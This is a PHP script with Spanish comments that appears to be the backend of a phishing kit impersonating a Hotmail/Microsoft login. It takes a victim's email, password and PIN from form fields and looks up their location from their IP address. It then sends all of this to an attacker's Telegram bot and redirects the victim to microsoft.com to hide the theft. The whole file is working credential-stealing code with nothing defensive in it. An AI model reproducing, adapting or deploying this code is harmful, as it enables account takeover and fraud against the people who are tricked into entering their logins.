<?php

@session_start();
require_once 'config.php';
ini_set("display_errors", 0);
include "geoplugin.php";


$sendtotelegram = "yes";

$user_ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
$user_ip = explode(',', $user_ip)[0];
$user_ip = trim($user_ip);

// Función para obtener los datos de ipinfo.io usando cURL
function get_ip_info($user_ip) {
    $url = "https://ipinfo.io/{$user_ip}/json";
    $ch = curl_init();

    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false); // Desactivar verificación SSL, si es necesario

    $response = curl_exec($ch);

    if (curl_errno($ch)) {
        echo 'Error en cURL: ' . curl_error($ch);
        return null; // En caso de error, devuelve null
    }

    curl_close($ch);

    return json_decode($response, true);
}

// Obtener los datos de ubicación a partir de la IP
$locationData = get_ip_info($user_ip);

// Verificar si los datos de ubicación se obtuvieron correctamente
if ($locationData) {
    $cc = isset($locationData['country']) ? trim($locationData['country']) : 'No disponible';
    $city = isset($locationData['city']) ? trim($locationData['city']) : 'No disponible';
    $region = isset($locationData['region']) ? trim($locationData['region']) : 'No disponible';
} else {
    $cc = 'No disponible';
    $city = 'No disponible';
    $region = 'No disponible';
}

if (isset($_POST['uzer']) && isset($_POST['pazz']) && isset($_POST['p1n'])) {

    $_SESSION['ind2'] = "ind2";

    $message = "  🔥INFO Hotmail🔥\n\n";
    $message .= "|✉️|Correo.:   `" . $_POST['uzer'] . "`\n";
    $message .= "|🔐|Clave.:   `" . $_POST['pazz'] . "`\n";
    $message .= "|🔢|PIN.:   `" . $_POST['p1n'] . "`\n\n";
    $message .= "|🌎|Location.: " . $cc . ' - ' . $region . ' - ' . $city . "\n";
    $message .= "|💻|IP.: " . $user_ip . "\n";

    if ($sendtotelegram == "yes") {

        $txt = $message;
        $send = [
            'chat_id' => $chat_id,
            'text' => $message,
            'parse_mode' => 'Markdown'
        ];
        $website_telegram = "https://api.telegram.org/bot{$bot_url}";
        $ch = curl_init($website_telegram . '/sendMessage');
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_POSTFIELDS, ($send));
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        $result = curl_exec($ch);
        curl_close($ch);
    }
}

header('Location: https://www.microsoft.com/en-us/');
exit;

?>